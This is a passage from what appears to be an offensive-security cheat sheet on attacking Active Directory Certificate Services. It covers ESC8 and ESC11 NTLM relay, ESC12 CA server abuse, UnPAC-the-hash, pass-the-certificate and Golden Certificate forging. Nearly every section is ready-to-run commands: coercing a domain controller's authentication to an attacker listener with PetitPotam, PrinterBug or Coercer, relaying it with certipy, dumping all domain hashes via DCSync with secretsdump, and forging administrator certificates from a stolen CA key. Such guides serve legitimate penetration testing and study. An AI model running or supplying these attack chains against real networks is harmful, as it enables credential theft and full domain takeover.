# ADCS Relay & CA Server Attacks

> Parent page: [ADCS Attack](adcs.md) | Related: [NTLM Relay Attacks](ntlm-relay.md)

## 9. ESC8 — NTLM Relay to AD CS HTTP Endpoints

Conditions:

- The CA has the Web Enrollment interface (`certsrv`) running over HTTP (or HTTPS without EPA).
- You can coerce NTLM authentication from a target (DC, server, or user).

Attack: relay the NTLM auth of a DC machine account to the CA `/certsrv/certfnsh.asp` endpoint, request a cert for the DC, then DCSync.

```bash
# Step 1: start the certipy relay listener
certipy relay -ca <CA_HOST> -template DomainController
```

```bash
# Step 2: coerce NTLM from the DC (pick any method)
# Option A: PetitPotam (MS-EFSRPC)
impacket-PetitPotam -u '<USERNAME>' -p '<PASSWORD>' <ATTACKER_IP> <DC_IP>

# Option B: PrinterBug (MS-RPRN)
printerbug.py '<DOMAIN>/<USERNAME>:<PASSWORD>'@<DC_IP> <ATTACKER_IP>

# Option C: Coercer (tries all methods)
Coercer coerce -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN> \
  --target <DC_IP> --listener-ip <ATTACKER_IP>
```

certipy relay catches the `DC$` auth and issues a DomainController cert (`<DC_HOSTNAME>$.pfx`).

```bash
# Step 3: authenticate as the DC machine account
certipy auth -pfx '<DC_HOSTNAME>$.pfx' -dc-ip <DC_IP>
# Output: DC$ NTLM hash + TGT
```

```bash
# Step 4: DCSync using the DC$ account
export KRB5CCNAME='<DC_HOSTNAME>$.ccache'
impacket-secretsdump -k -no-pass '<DOMAIN>/<DC_HOSTNAME>$'@<DC_IP>
```

```bash
# Or with the NTLM hash
impacket-secretsdump -hashes :<NT_HASH> '<DOMAIN>/<DC_HOSTNAME>$'@<DC_IP> -just-dc-ntlm
```

---


## 12. ESC11 — NTLM Relay to ICPR (RPC)

Conditions:

- The CA RPC endpoint (MS-ICPR) does not enforce packet privacy (`IF_ENFORCES_ENCRYPTION_ICPR` not set).
- You can coerce NTLM from a target.

Attack: same concept as ESC8, but over RPC instead of HTTP.

```bash
# Step 1: start the certipy relay in RPC mode
certipy relay -ca <CA_HOST> -template DomainController -target rpc://<CA_HOST>
```

```bash
# Step 2: coerce NTLM from the DC
impacket-PetitPotam -u '<USERNAME>' -p '<PASSWORD>' <ATTACKER_IP> <DC_IP>
# or
Coercer coerce -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN> \
  --target <DC_IP> --listener-ip <ATTACKER_IP>
```

```bash
# Steps 3-4: same as ESC8 — auth + DCSync
certipy auth -pfx '<DC_HOSTNAME>$.pfx' -dc-ip <DC_IP>
impacket-secretsdump -k -no-pass '<DOMAIN>/<DC_HOSTNAME>$'@<DC_IP>
```

---

## 13. ESC12 — Shell Access to CA Server

Condition: you have local admin or shell access on the CA server (via RCE, RBCD on the CA computer, etc.).

Attack: use certutil or CA admin tools to issue arbitrary certificates.

```cmd
certutil -config "<CA_HOST>\<CA_NAME>" -submit -attrib "CertificateTemplate:User\nSAN:upn=Administrator@<DOMAIN>" req.csr
```

```bash
# Or via certipy if you have CA admin rights from the shell
certipy ca -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' -ca '<CA_NAME>' \
  -enable-flag EDITF_ATTRIBUTESUBJECTALTNAME2 -dc-ip <DC_IP>
```

You can also install the RSAT CA tools and use `certsrv.msc` on the CA server.

---


## 18. Domain Escalation via Certificate Abuse

### 18.1 PKINIT → NTLM via UnPAC-the-Hash

When PKINIT auth works but you need an NTLM hash (for example, for pass-the-hash), extract it from the PADATA.

```bash
# certipy auth already prints the NTLM hash
certipy auth -pfx Administrator.pfx -dc-ip <DC_IP>
# Output: Got hash for 'Administrator@<DOMAIN>': <LM_HASH>:<NT_HASH>
```

```bash
# Manual with PKINITtools
gettgtpkinit.py -cert-pfx Administrator.pfx -key-pass '' \
  '<DOMAIN>/Administrator' Administrator.ccache
export KRB5CCNAME=Administrator.ccache
getnthash.py -key <AS_REP_KEY> '<DOMAIN>/Administrator'
```

### 18.2 Pass-the-Certificate

```bash
# Use the PFX directly for WinRM
evil-winrm -i <TARGET_IP> -S -c admin.crt -k admin.key

# Or convert PFX → PEM for tools that need it
openssl pkcs12 -in Administrator.pfx -nocerts -out admin.key -nodes
openssl pkcs12 -in Administrator.pfx -clcerts -nokeys -out admin.crt
```

### 18.3 Forge Certificates with Stolen CA Private Key

If you have access to the CA server (ESC12 or Domain Admin on the CA):

```bash
# Step 1: extract the CA cert and private key (needs local admin on the CA server)
certipy ca -backup -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' \
  -ca '<CA_NAME>' -dc-ip <DC_IP>
# Output: <CA_NAME>.pfx
```

```bash
# Step 2: forge any certificate (Golden Certificate)
certipy forge -ca-pfx '<CA_NAME>.pfx' \
  -upn 'Administrator@<DOMAIN>' \
  -subject 'CN=Administrator,CN=Users,DC=<DOMAIN>,DC=<TLD>'
# Output: Administrator_forged.pfx
```

```bash
# Step 3: authenticate
certipy auth -pfx Administrator_forged.pfx -dc-ip <DC_IP>
```

> Forged certs bypass template restrictions. They work until the CA cert expires or is revoked.

---

